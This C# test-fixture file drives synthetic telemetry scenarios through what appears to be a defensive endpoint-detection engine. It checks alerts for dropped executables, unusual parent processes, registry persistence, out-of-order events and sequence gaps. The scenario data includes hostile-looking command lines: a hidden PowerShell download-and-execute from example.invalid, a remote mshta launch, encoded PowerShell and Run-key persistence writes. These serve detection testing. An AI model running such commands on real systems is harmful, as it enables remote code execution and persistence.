using System.Net;
using System.Text;

using LUAV.Core.Persistence;
using LUAV.Detection.Inspection;
using LUAV.Detection.Rules;
using LUAV.Domain.Inspection;
using LUAV.Domain.Intelligence;
using LUAV.Domain.Telemetry;
using LUAV.Intelligence;
using LUAV.Sensor.Contracts;
using LUAV.Storage.Sqlite;

namespace LUAV.Tests.Unit.Fixtures;

/// <summary>A settable clock for deterministic runs.</summary>
public sealed class ManualTime(DateTimeOffset start) : TimeProvider
{
    /// <summary>Current time.</summary>
    public DateTimeOffset Now { get; set; } = start;

    /// <inheritdoc />
    public override DateTimeOffset GetUtcNow() => Now;
}

/// <summary>
/// Builds M4-shaped events for synthetic scenarios. The events are synthetic by construction and labelled so (source
/// ids start with "fixture-"); they exercise the real engine, never stand in for live telemetry.
/// </summary>
public sealed class EventFactory(DateTimeOffset t0)
{
    private readonly Dictionary<string, long> _seq = new(StringComparer.Ordinal);

    /// <summary>Source time of the next event.</summary>
    public DateTimeOffset Clock { get; set; } = t0;

    /// <summary>Advances the clock.</summary>
    public EventFactory Wait(double seconds)
    {
        Clock = Clock.AddSeconds(seconds);
        return this;
    }

    /// <summary>Sets the next sequence number of a source (to simulate gaps or restarts).</summary>
    public void SetSequence(string source, long next) => _seq[source] = next - 1;

    /// <summary>Process start.</summary>
    public ProcessEvent Start(int pid, ulong seq, string image, int? ppid = null, ulong? pseq = null, string? cmd = null) => new()
    {
        EventId = Guid.NewGuid(),
        SourceId = "fixture-process",
        Sequence = Next("fixture-process"),
        Timestamp = Clock,
        ReceivedAt = Clock,
        Action = EventAction.ProcessStart,
        Process = new ProcessIdentity(pid, Clock, seq),
        Parent = ppid is { } p ? new ProcessIdentity(p, null, pseq) : null,
        ImagePath = image,
        CommandLine = cmd ?? $"\"{image}\"",
    };

    /// <summary>Process stop.</summary>
    public ProcessEvent Stop(int pid, ulong seq) => new()
    {
        EventId = Guid.NewGuid(),
        SourceId = "fixture-process",
        Sequence = Next("fixture-process"),
        Timestamp = Clock,
        ReceivedAt = Clock,
        Action = EventAction.ProcessStop,
        Process = new ProcessIdentity(pid, null, seq),
    };

    /// <summary>File event.</summary>
    public FileEvent File(int pid, EventAction action, string path, string? newPath = null) => new()
    {
        EventId = Guid.NewGuid(),
        SourceId = "fixture-file",
        Sequence = Next("fixture-file"),
        Timestamp = Clock,
        ReceivedAt = Clock,
        Action = action,
        Process = new ProcessIdentity(pid, null),
        Path = path,
        NewPath = newPath,
    };

    /// <summary>Image load.</summary>
    public ImageLoadEvent Load(int pid, string path) => new()
    {
        EventId = Guid.NewGuid(),
        SourceId = "fixture-image",
        Sequence = Next("fixture-image"),
        Timestamp = Clock,
        ReceivedAt = Clock,
        Action = EventAction.ImageLoad,
        Process = new ProcessIdentity(pid, null),
        Path = path,
    };

    /// <summary>Registry value set.</summary>
    public RegistryEvent Reg(int pid, string key, string value, bool complete = true) => new()
    {
        EventId = Guid.NewGuid(),
        SourceId = "fixture-registry",
        Sequence = Next("fixture-registry"),
        Timestamp = Clock,
        ReceivedAt = Clock,
        Action = EventAction.RegistrySetValue,
        Process = new ProcessIdentity(pid, null),
        KeyPath = key,
        ValueName = value,
        KeyPathComplete = complete,
    };

    /// <summary>Outbound TCP connection.</summary>
    public NetworkEvent Connect(int pid, string remote) => new()
    {
        EventId = Guid.NewGuid(),
        SourceId = "fixture-network",
        Sequence = Next("fixture-network"),
        Timestamp = Clock,
        ReceivedAt = Clock,
        Action = EventAction.NetworkConnect,
        Process = new ProcessIdentity(pid, null),
        Transport = NetworkTransport.Tcp,
        Local = IPEndPoint.Parse("10.0.0.5:50000"),
        Remote = IPEndPoint.Parse(remote),
    };

    private long Next(string source) => _seq[source] = _seq.GetValueOrDefault(source) + 1;
}

/// <summary>Outcome of one scenario: expected versus actual, with timings.</summary>
public sealed record ScenarioResult(string Name, bool Passed, IReadOnlyList<string> Expected, IReadOnlyList<string> Actual, string Detail, double Milliseconds, int FalsePositives, int Missed);

/// <summary>
/// Deterministic intelligence scenarios over the real engine, real M5 inspections of harmless fixture files written to a
/// temporary folder, and a real SQLite database. Results describe these fixtures only, not real-world accuracy.
/// </summary>
public sealed class IntelScenarios : IDisposable
{
    private static readonly string[] TimelineOrder = ["event:FileCreate", "event:ProcessStart", "alert:created"];

    private readonly string _dir;
    private readonly FileInspector _inspector;
    private readonly List<ScenarioResult> _results = [];

    /// <summary>Creates the fixture folder and database.</summary>
    public IntelScenarios(string? workDir = null)
    {
        _dir = workDir ?? Directory.CreateTempSubdirectory("luav-intel-").FullName;
        Directory.CreateDirectory(_dir);
        var hashes = new HashIntelligence();
        _inspector = new FileInspector(new FileInspectorOptions(), hashes, BuiltInRules.Create(hashes));
        Database = new LuavDatabase(Path.Combine(_dir, "intel.db"));
        Database.InitializeAsync(CancellationToken.None).GetAwaiter().GetResult();
        Store = new SqliteIntelligenceStore(Database);
        Inspections = new SqliteInspectionStore(Database);
    }

    /// <summary>The scenario database.</summary>
    public LuavDatabase Database { get; }

    /// <summary>Intelligence store under test.</summary>
    public SqliteIntelligenceStore Store { get; }

    /// <summary>Inspection store (M5).</summary>
    public SqliteInspectionStore Inspections { get; }

    /// <summary>Results so far.</summary>
    public IReadOnlyList<ScenarioResult> Results => _results;

    /// <summary>Total events processed across scenarios and wall time spent (for throughput).</summary>
    public (long Events, double Milliseconds) Throughput { get; private set; }

    /// <inheritdoc />
    public void Dispose()
    {
        Microsoft.Data.Sqlite.SqliteConnection.ClearAllPools();
        try
        {
            Directory.Delete(_dir, recursive: true);
        }
        catch (IOException)
        {
            // Best effort: a temp folder left behind is not a test failure.
        }
    }

    /// <summary>Runs every scenario.</summary>
    public async Task<IReadOnlyList<ScenarioResult>> RunAllAsync(CancellationToken ct)
    {
        await NormalExecution(ct);
        await DroppedExecution(ct);
        await Ancestry(ct);
        await ModuleLoad(ct);
        await Registry(ct);
        await Network(ct);
        await OutOfOrder(ct);
        await Duplicates(ct);
        await MissingEvents(ct);
        await PidReuse(ct);
        await Termination(ct);
        await SensorRestart(ct);
        await BufferLoss(ct);
        await IncompleteLineage(ct);
        await DuplicateAlertPrevention(ct);
        await Script(ct);
        await MultiStage(ct);
        await RansomwareFoundation(ct);
        await EvidencePersistence(ct);
        await Timeline(ct);
        return _results;
    }

    /// <summary>A fresh core and a feed helper that sequences, processes, inspects and persists like the engine.</summary>
    private sealed class Run(IntelScenarios owner, DateTimeOffset t0)
    {
        public IntelligenceCore Core { get; } = new();

        public EventFactory F { get; } = new(t0);

        public List<IntelAlert> Alerts { get; } = [];

        public List<BehaviourFinding> AllFindings => [.. Alerts.SelectMany(a => a.Findings)];

        public long Events { get; private set; }

        public async Task FeedAsync(CancellationToken ct, params SensorEvent[] events)
        {
            foreach (var e in events)
            {
                Core.Ingest(e, e.ReceivedAt);
                Events++;
            }

            await SettleAsync(ct);
        }

        public async Task SettleAsync(CancellationToken ct, bool flush = true)
        {
            var output = Core.Tick(F.Clock.AddSeconds(10), flush);
            await PersistAsync(output, ct);
            foreach (var path in output.InspectionRequests)
            {
                if (!File.Exists(path))
                {
                    continue;
                }

                var started = F.Clock;
                var result = await owner._inspector.InspectFileAsync(path, ct);
                await owner.Inspections.AddAsync(result, ct);
                await PersistAsync(Core.ApplyInspection(path, result, started, F.Clock.AddSeconds(1)), ct);
            }
        }

        private async Task PersistAsync(CoreOutput output, CancellationToken ct)
        {
            foreach (var c in output.Alerts)
            {
                var saved = await owner.Store.SaveAlertAsync(c.Alert, c.Events, c.Processes, c.History, ct);
                if (!saved.IsSuccess && saved.Error!.Code != "intel.alert.duplicate")
                {
                    throw new InvalidOperationException(saved.Error.Message);
                }

                Alerts.RemoveAll(a => a.Id == c.Alert.Id);
                Alerts.Add(c.Alert);
            }

            if (output.Gaps.Count > 0)
            {
                await owner.Store.AddGapsAsync(output.Gaps, ct);
            }
        }
    }

    private string Fixture(string relative, byte[] content)
    {
        var path = Path.Combine(_dir, relative);
        Directory.CreateDirectory(Path.GetDirectoryName(path)!);
        File.WriteAllBytes(path, content);
        return path;
    }

    private string UserTemp(string name, byte[] content) => Fixture(Path.Combine("Users", "u", "AppData", "Local", "Temp", name), content);

    private static string DropperSha256 => Convert.ToHexStringLower(System.Security.Cryptography.SHA256.HashData(SuspiciousPe()));

    private static byte[] SuspiciousPe() => new PeBuilder { EntryPointOverride = 0x0090_0000 }
        .Section(".text", PeBuilder.Code | PeBuilder.Execute | PeBuilder.Read | PeBuilder.Write, PeBuilder.Random(0x2000))
        .Imports("KERNEL32.dll", "LoadLibraryA", "GetProcAddress").Build();

    private async Task Record(string name, IEnumerable<string> expected, Func<Task<(IEnumerable<string> Actual, bool Ok, string Detail)>> body, int forbiddenIfAny = 0)
    {
        var sw = System.Diagnostics.Stopwatch.StartNew();
        IEnumerable<string> actual;
        bool ok;
        string detail;
        try
        {
            (actual, ok, detail) = await body();
        }
#pragma warning disable CA1031 // A scenario that throws is a failed scenario, reported with the exception.
        catch (Exception ex)
#pragma warning restore CA1031
        {
            (actual, ok, detail) = ([], false, $"{ex.GetType().Name}: {ex.Message}");
        }

        var exp = expected.ToList();
        var act = actual.Distinct().ToList();
        var missed = exp.Count(e => !act.Contains(e));
        var fp = act.Count(a => !exp.Contains(a));
        _results.Add(new ScenarioResult(name, ok && missed == 0 && fp <= forbiddenIfAny, exp, act, detail, sw.Elapsed.TotalMilliseconds, fp, missed));
    }

    private static IEnumerable<string> Alerted(Run r) => r.Alerts.SelectMany(a => a.Findings).Where(f => !f.Weak).Select(f => f.RuleId).Distinct();

    private async Task NormalExecution(CancellationToken ct) => await Record("normal-execution", [], async () =>
    {
        var r = new Run(this, DateTimeOffset.Parse("2026-12-16T10:00:00Z", System.Globalization.CultureInfo.InvariantCulture));
        var notepad = Fixture(@"Windows\System32\notepad.exe", PeBuilder.Plain().Build());
        await r.FeedAsync(ct,
            r.F.Start(100, 1, @"C:\Windows\explorer.exe"),
            r.F.Wait(1).Start(200, 2, notepad, 100, 1),
            r.F.Wait(1).File(200, EventAction.FileWrite, @"C:\Users\u\Documents\notes.txt"),
            r.F.Reg(200, @"HKU\S-1-5-21-1\Software\Microsoft\Notepad", "fWrap"),
            r.F.Connect(200, "1.1.1.1:443"),
            r.F.Wait(1).Stop(200, 2));
        Throughput = (Throughput.Events + r.Events, Throughput.Milliseconds);
        return (Alerted(r), r.Alerts.Count == 0, $"{r.Alerts.Count} alert(s); clean image inspected: {r.Core.Counters.Inspections}");
    });

    private async Task DroppedExecution(CancellationToken ct) => await Record("A-dropped-execution", ["execution.flagged-image", "chain.multi-stage"], async () =>
    {
        var r = new Run(this, DateTimeOffset.Parse("2026-12-16T10:10:00Z", System.Globalization.CultureInfo.InvariantCulture));
        var dropper = UserTemp("luav-fixture-a.exe", SuspiciousPe()); // harmless built PE; no EICAR on disk (Defender rightly removes it)
        await r.FeedAsync(ct,
            r.F.Start(300, 10, @"C:\Program Files\Browser\browser.exe"),
            r.F.Wait(2).File(300, EventAction.FileCreate, dropper),
            r.F.File(300, EventAction.FileWrite, dropper),
            r.F.Wait(3).Start(310, 11, dropper, 300, 10));
        var f = r.AllFindings.FirstOrDefault(x => x.RuleId == "execution.flagged-image");
        var dropEvidence = f?.Evidence.Any(e => e.Kind == IntelEvidenceKind.Event && e.Note.StartsWith("File written", StringComparison.Ordinal)) == true;
        return (Alerted(r), f is not null && dropEvidence && f.Evidence.Any(e => e.Kind == IntelEvidenceKind.Inspection),
            f is null ? $"no finding; inspections {r.Core.Counters.Inspections}; state {(r.Core.Files.Get(dropper) is { } st ? $"created={st.Created is not null} written={st.Written is not null} insp={st.Inspection?.Result.Verdict}:{st.Inspection?.Result.Reason} valid={st.ValidInspection is not null}" : "none")}; history {r.Core.Graph.History(dropper).Count}" : $"{f.Severity}/{f.Confidence}: {f.Explanation}");
    });

    private async Task Ancestry(CancellationToken ct) => await Record("B-ancestry", ["lineage.unusual-parent"], async () =>
    {
        var r = new Run(this, DateTimeOffset.Parse("2026-12-16T10:20:00Z", System.Globalization.CultureInfo.InvariantCulture));
        await r.FeedAsync(ct,
            r.F.Start(400, 20, @"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE"),
            r.F.Wait(5).Start(410, 21, @"C:\Windows\System32\cmd.exe", 400, 20, "cmd.exe /c whoami"));
        return (Alerted(r), r.Alerts.Count == 1, r.Alerts.FirstOrDefault()?.Title ?? "no alert");
    });

    private async Task ModuleLoad(CancellationToken ct) => await Record("C-module-load", ["module.flagged-load"], async () =>
    {
        var r = new Run(this, DateTimeOffset.Parse("2026-12-16T10:30:00Z", System.Globalization.CultureInfo.InvariantCulture));
        var dll = UserTemp("helper.dll", SuspiciousPe());
        await r.FeedAsync(ct,
            r.F.Start(500, 30, @"C:\Program Files\App\app.exe"),
            r.F.Wait(1).Load(500, dll));
        var f = r.AllFindings.FirstOrDefault(x => x.RuleId == "module.flagged-load");
        return (Alerted(r), f is not null, f?.Explanation ?? "no finding");
    });

    private async Task Registry(CancellationToken ct) => await Record("E-registry", ["registry.persistence", "chain.multi-stage"], async () =>
    {
        var r = new Run(this, DateTimeOffset.Parse("2026-12-16T10:40:00Z", System.Globalization.CultureInfo.InvariantCulture));
        await r.FeedAsync(ct,
            r.F.Start(600, 40, @"C:\Users\u\AppData\Local\Temp\upd\run.exe"),
            r.F.Wait(1).Reg(600, @"HKU\S-1-5-21-1\Software\Microsoft\Windows\CurrentVersion\Run", "Updater"),
            r.F.Start(610, 41, @"C:\Program Files\Vendor\setup.exe"),
            r.F.Wait(1).Reg(610, @"\REGISTRY\MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Run", "VendorTray"));
        var weakInstaller = r.Core.OpenAlerts.SelectMany(a => a.Findings).Any(f => f.RuleId == "registry.persistence" && f.SubjectProcess.StartsWith("610", StringComparison.Ordinal));
        return (Alerted(r), r.Alerts.Count == 1 && !weakInstaller, $"{r.Alerts.Count} alert(s); installer write alerted alone: {weakInstaller}");
    });

    private async Task Network(CancellationToken ct) => await Record("F-network", ["lineage.unusual-parent", "network.process-correlation"], async () =>
    {
        var r = new Run(this, DateTimeOffset.Parse("2026-12-16T10:50:00Z", System.Globalization.CultureInfo.InvariantCulture));
        await r.FeedAsync(ct,
            r.F.Start(700, 50, @"C:\Program Files\Microsoft Office\root\Office16\EXCEL.EXE"),
            r.F.Wait(1).Start(710, 51, @"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", 700, 50, "powershell.exe -nop"),
            r.F.Wait(1).Connect(710, "203.0.113.7:8443"));
        var alert = r.Alerts.SingleOrDefault();
        return (Alerted(r), alert is not null && alert.Network.Contains("203.0.113.7:8443") && alert.Assessment.IndependentGroups == 1,
            alert is null ? "no alert" : $"network: {string.Join(", ", alert.Network)}; independent groups {alert.Assessment.IndependentGroups} (network finding derives from lineage)");
    });

    private async Task OutOfOrder(CancellationToken ct) => await Record("out-of-order", ["lineage.unusual-parent", "script.unusual-context", "chain.multi-stage"], async () =>
    {
        var r = new Run(this, DateTimeOffset.Parse("2026-12-16T11:00:00Z", System.Globalization.CultureInfo.InvariantCulture));
        var parent = r.F.Start(800, 60, @"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE");
        var child = r.F.Wait(1).Start(810, 61, @"C:\Windows\System32\mshta.exe", 800, 60, "mshta.exe http://example.invalid/a.hta");
        var write = r.F.Wait(1).File(810, EventAction.FileWrite, @"C:\Users\u\x.txt");

        // Delivered in reverse: child and its activity arrive before the parent start (different sensor sessions).
        foreach (var e in new SensorEvent[] { write, child, parent })
        {
            r.Core.Ingest(e, r.F.Clock);
        }

        r.Core.Tick(r.F.Clock.AddSeconds(0.5)); // inside the reorder window nothing is processed yet
        var heldBack = r.Core.Counters.Processed == 0;
        await r.SettleAsync(ct);
        var linked = r.Core.Graph.Get("810#61")?.ParentKey == "800#60";
        var fileAttributed = r.Core.Graph.Get("810#61")?.Files.Count == 1;
        return (Alerted(r), heldBack && linked && fileAttributed && r.Core.Counters.Late == 0, $"held until window: {heldBack}; parent linked: {linked}; file attributed: {fileAttributed}; late: {r.Core.Counters.Late}");
    });

    private async Task Duplicates(CancellationToken ct) => await Record("duplicates", ["lineage.unusual-parent", "script.unusual-context", "chain.multi-stage"], async () =>
    {
        var r = new Run(this, DateTimeOffset.Parse("2026-12-16T11:10:00Z", System.Globalization.CultureInfo.InvariantCulture));
        var p = r.F.Start(900, 70, @"C:\Program Files\Microsoft Office\root\Office16\OUTLOOK.EXE");
        var c = r.F.Wait(1).Start(910, 71, @"C:\Windows\System32\wscript.exe", 900, 70, @"wscript.exe C:\Users\u\Downloads\invoice.js");
        var copy = c with { EventId = Guid.NewGuid(), SourceId = "fixture-process-2", Sequence = 1 }; // same occurrence via another session
        await r.FeedAsync(ct, p, c, c, copy, p);
        return (Alerted(r), r.Core.Counters.Duplicates == 3 && r.Alerts.Count == 1 && r.Alerts[0].Findings.Count(f => f.RuleId == "lineage.unusual-parent") == 1,
            $"duplicates refused: {r.Core.Counters.Duplicates}; alerts: {r.Alerts.Count}");
    });

    private async Task MissingEvents(CancellationToken ct) => await Record("missing-events", ["lineage.unusual-parent"], async () =>
    {
        var r = new Run(this, DateTimeOffset.Parse("2026-12-16T11:20:00Z", System.Globalization.CultureInfo.InvariantCulture));
        var parent = r.F.Start(1000, 80, @"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE");
        r.F.SetSequence("fixture-process", 50); // 48 events never delivered
        var child = r.F.Wait(1).Start(1010, 81, @"C:\Windows\System32\cmd.exe", 1000, 80);
        r.Core.ApplyHealth([new SensorHealthReport("fixture-process", SensorHealthState.Healthy, r.F.Clock, SensorMetrics.Empty, null)], r.F.Clock);
        r.Core.ApplyHealth([new SensorHealthReport("fixture-process", SensorHealthState.Degraded, r.F.Clock, SensorMetrics.Empty with { Dropped = 48 }, "queue full")], r.F.Clock);
        await r.FeedAsync(ct, parent, child);
        var alert = r.Alerts.SingleOrDefault();
        var gap = r.Core.Ledger.Totals.GetValueOrDefault("sequence-gap");
        return (Alerted(r), alert?.Assessment.Completeness == TelemetryCompleteness.Degraded && gap == 48,
            $"sequence gap {gap}; completeness {alert?.Assessment.Completeness}; {(alert is { Assessment.Explanation.Count: > 0 } ? alert.Assessment.Explanation[^1] : "")}");
    });

    private async Task PidReuse(CancellationToken ct) => await Record("pid-reuse", [], async () =>
    {
        var r = new Run(this, DateTimeOffset.Parse("2026-12-16T11:30:00Z", System.Globalization.CultureInfo.InvariantCulture));
        await r.FeedAsync(ct,
            r.F.Start(1100, 90, @"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE"),
            r.F.Wait(1).Stop(1100, 90),
            r.F.Wait(1).Start(1100, 91, @"C:\Windows\System32\notepad.exe"), // same PID, new instance
            r.F.Wait(1).Start(1110, 92, @"C:\Windows\System32\cmd.exe", 1100, 91),
            r.F.Wait(1).File(1100, EventAction.FileWrite, @"C:\Users\u\after-reuse.txt"));
        var child = r.Core.Graph.Get("1110#92");
        var word = r.Core.Graph.Get("1100#90");
        var notepad = r.Core.Graph.Get("1100#91");
        var ok = child?.ParentKey == "1100#91" && word?.Exited is not null && word.Files.Count == 0 && notepad?.Files.Count == 1;
        return (Alerted(r), ok && r.Alerts.Count == 0, $"child parent: {child?.ParentKey}; old instance files: {word?.Files.Count}; new instance files: {notepad?.Files.Count}");
    });

    private async Task Termination(CancellationToken ct) => await Record("process-termination", ["lineage.unusual-parent"], async () =>
    {
        var r = new Run(this, DateTimeOffset.Parse("2026-12-16T11:40:00Z", System.Globalization.CultureInfo.InvariantCulture));
        await r.FeedAsync(ct,
            r.F.Start(1200, 100, @"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE"),
            r.F.Wait(1).Start(1210, 101, @"C:\Windows\System32\cmd.exe", 1200, 100),
            r.F.Wait(1).Stop(1210, 101),
            r.F.Wait(1).Stop(1200, 100));
        var alert = r.Alerts.Single();
        var stored = await Store.GetAlertAsync(alert.Id, ct);
        var node = r.Core.Graph.Get("1210#101");
        var ancestors = r.Core.Graph.Ancestors("1210#101").Select(a => a.Key).ToList();
        return (Alerted(r), stored?.Status == AlertStatus.New && node?.Exited is not null && ancestors.SequenceEqual(["1200#100"]),
            $"status after exit: {stored?.Status}; ancestors kept: {string.Join(",", ancestors)}");
    });

    private async Task SensorRestart(CancellationToken ct) => await Record("sensor-restart", ["lineage.unusual-parent"], async () =>
    {
        var r = new Run(this, DateTimeOffset.Parse("2026-12-16T11:50:00Z", System.Globalization.CultureInfo.InvariantCulture));
        var a = r.F.Start(1300, 110, @"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE");
        r.F.SetSequence("fixture-process", 1); // the sensor restarted: numbering starts again
        var b = r.F.Wait(1).Start(1310, 111, @"C:\Windows\System32\cmd.exe", 1300, 110);
        await r.FeedAsync(ct, a, b);
        var alert = r.Alerts.SingleOrDefault();
        var restarts = r.Core.Ledger.Totals.GetValueOrDefault("restart");
        return (Alerted(r), restarts >= 1 && alert?.Assessment.Completeness == TelemetryCompleteness.Degraded, $"restarts recorded: {restarts}; completeness: {alert?.Assessment.Completeness}");
    });

    private async Task BufferLoss(CancellationToken ct) => await Record("buffer-loss", [], async () =>
    {
        var time = new ManualTime(DateTimeOffset.Parse("2026-12-16T12:00:00Z", System.Globalization.CultureInfo.InvariantCulture));
        var core = new IntelligenceCore();
        using var engine = new IntelligenceEngine(core, Store, null, null, new IntelligenceOptions { QueueCapacity = 16 }, time);
        var f = new EventFactory(time.Now);
        var accepted = 0;
        for (var i = 0; i < 100; i++)
        {
            accepted += engine.Offer(f.Wait(0.01).File(1400, EventAction.FileWrite, $@"C:\Users\u\f{i}.txt")) ? 1 : 0;
        }

        time.Now = time.Now.AddSeconds(5);
        var output = await engine.StepAsync(flush: true, ct);
        var drop = output.Gaps.FirstOrDefault(g => g.Kind == "intel-queue-drop");
        var health = engine.CheckHealth(time.Now).Single();
        return ([], accepted == 16 && engine.QueueDrops == 84 && drop?.Count == 84 && health.Status != LUAV.Domain.Health.HealthStatus.Healthy && health.Detail!.Contains("84 event(s) dropped", StringComparison.Ordinal),
            $"accepted {accepted}, dropped {engine.QueueDrops}; gap recorded: {drop?.Count}; health: {health.Status} ({health.Detail})");
    });

    private async Task IncompleteLineage(CancellationToken ct) => await Record("incomplete-lineage", [], async () =>
    {
        var r = new Run(this, DateTimeOffset.Parse("2026-12-16T12:10:00Z", System.Globalization.CultureInfo.InvariantCulture));
        await r.FeedAsync(ct, r.F.Start(1510, 121, @"C:\Windows\System32\cmd.exe", 1500, 120)); // parent never observed
        var node = r.Core.Graph.Get("1510#121");
        var ok = node is { ParentKey: null, ReportedParentPid: 1500 } && r.Core.Graph.Ancestors("1510#121").Count == 0 && r.Alerts.Count == 0;
        return ([], ok, $"parent link: {node?.ParentKey ?? "none"}; reported parent pid: {node?.ReportedParentPid}");
    });

    private async Task DuplicateAlertPrevention(CancellationToken ct) => await Record("duplicate-alert-prevention", ["lineage.unusual-parent"], async () =>
    {
        var t0 = DateTimeOffset.Parse("2026-12-16T12:20:00Z", System.Globalization.CultureInfo.InvariantCulture);
        var first = new Run(this, t0);
        var p = first.F.Start(1600, 130, @"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE");
        var c = first.F.Wait(1).Start(1610, 131, @"C:\Windows\System32\cmd.exe", 1600, 130);
        await first.FeedAsync(ct, p, c);
        var before = (await Store.GetAlertsAsync(10_000, ct)).Count;

        // A restarted engine (fresh core) sees the same events again: the store refuses the duplicate alert.
        var second = new Run(this, t0);
        await second.FeedAsync(ct, p, c);
        var after = (await Store.GetAlertsAsync(10_000, ct)).Count;
        return (Alerted(first), first.Alerts.Count == 1 && after == before, $"alerts stored before {before}, after re-ingestion {after}");
    });

    private async Task Script(CancellationToken ct) => await Record("D-script", ["script.unusual-context"], async () =>
    {
        var r = new Run(this, DateTimeOffset.Parse("2026-12-16T12:30:00Z", System.Globalization.CultureInfo.InvariantCulture));
        await r.FeedAsync(ct,
            r.F.Start(1700, 140, @"C:\Windows\explorer.exe"),
            r.F.Wait(1).Start(1710, 141, @"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", 1700, 140,
                "powershell.exe -w hidden -c \"IEX (New-Object Net.WebClient).DownloadString('http://example.invalid/a')\""),
            r.F.Wait(1).Start(1720, 142, @"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", 1700, 140, "powershell.exe -EncodedCommand SQBFAFgAIAAoAEcAZQB0AC0ARABhAHQAZQAp"));
        var encodedOnlyAlerted = r.Alerts.Any(a => a.Processes.Contains("1720#142"));
        return (Alerted(r), r.Alerts.Count == 1 && !encodedOnlyAlerted, $"alerts: {r.Alerts.Count}; encoded-only command alerted alone: {encodedOnlyAlerted}");
    });

    private async Task MultiStage(CancellationToken ct) => await Record("G-multi-stage", ["chain.multi-stage"], async () =>
    {
        var r = new Run(this, DateTimeOffset.Parse("2026-12-16T12:40:00Z", System.Globalization.CultureInfo.InvariantCulture));
        await r.FeedAsync(ct,
            r.F.Start(1800, 150, @"C:\Users\u\Downloads\tool.exe"),                                   // weak: user-writable location
            r.F.Wait(1).Start(1810, 151, @"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", 1800, 150, "powershell.exe -enc SQBFAFgAIAAoAEcAZQB0AC0ARABhAHQAZQAp"), // weak: encoded only
            r.F.Wait(1).Reg(1810, @"HKU\S-1-5-21-1\Software\Microsoft\Windows\CurrentVersion\Run", "Tool")); // weak: writer in System32
        var alert = r.Alerts.SingleOrDefault();
        var onlyWeakBase = alert?.Findings.Where(f => f.RuleId != "chain.multi-stage").All(f => f.Weak) == true;
        return (Alerted(r), alert is not null && onlyWeakBase && alert.Assessment.Severity == LUAV.Domain.Detection.Severity.Medium,
            alert is null ? "no alert" : $"{alert.Title}; {alert.Assessment.IndependentGroups} groups; {alert.Assessment.Severity}/{alert.Assessment.Confidence}");
    });

    private async Task RansomwareFoundation(CancellationToken ct) => await Record("ransomware-foundation", [], async () =>
    {
        var r = new Run(this, DateTimeOffset.Parse("2026-12-16T12:50:00Z", System.Globalization.CultureInfo.InvariantCulture));
        var events = new List<SensorEvent> { r.F.Start(1900, 160, @"C:\Program Files\Backup\backup.exe") };
        for (var i = 0; i < 60; i++)
        {
            events.Add(r.F.Wait(0.2).File(1900, EventAction.FileRename, $@"C:\Users\u\Pictures\p{i}.jpg", $@"C:\Users\u\Pictures\p{i}.jpg.bak"));
        }

        await r.FeedAsync(ct, [.. events]);

        // Mass change alone is weak supporting evidence: recorded, not alerted.
        return ([], r.Alerts.Count == 0 && r.Core.Counters.Findings >= 1, $"findings {r.Core.Counters.Findings} (weak), alerts {r.Alerts.Count}");
    });

    private async Task EvidencePersistence(CancellationToken ct) => await Record("evidence-persistence", [], async () =>
    {
        var alerts = await Store.GetAlertsAsync(10_000, ct);
        var total = 0;
        var unresolved = new List<string>();
        foreach (var e in alerts.SelectMany(a => a.Findings).SelectMany(f => f.Evidence))
        {
            total++;
            if (!await Store.ResolvesAsync(e, ct))
            {
                unresolved.Add($"{e.Kind}:{e.Id}");
            }
        }

        return ([], alerts.Count > 0 && total > 0 && unresolved.Count == 0, $"{total} evidence references across {alerts.Count} alerts; unresolved: {string.Join(", ", unresolved.Take(5))}");
    });

    private async Task Timeline(CancellationToken ct) => await Record("timeline-reconstruction", [], async () =>
    {
        var alert = (await Store.GetAlertsAsync(10_000, ct)).First(a => a.Findings.Any(f => f.RuleId == "execution.flagged-image"));
        var timeline = await Store.GetTimelineAsync(new TimelineQuery(TimelineScope.Alert, alert.Id.ToString()), ct);
        var kinds = timeline.Select(t => t.Kind).ToList();
        var ordered = timeline.Zip(timeline.Skip(1)).All(p => p.First.At <= p.Second.At);
        var expected = TimelineOrder;
        var positions = expected.Select(k => kinds.IndexOf(k)).ToList();
        var sequence = positions.All(p => p >= 0) && positions.Zip(positions.Skip(1)).All(p => p.First < p.Second);
        var bySha = await Store.GetTimelineAsync(new TimelineQuery(TimelineScope.Sha256, DropperSha256), ct);
        return ([], ordered && sequence && kinds.Contains("inspection") && bySha.Count > 0, $"{timeline.Count} entries: {string.Join(" → ", kinds.Take(8))}; by SHA-256: {bySha.Count}");
    });
}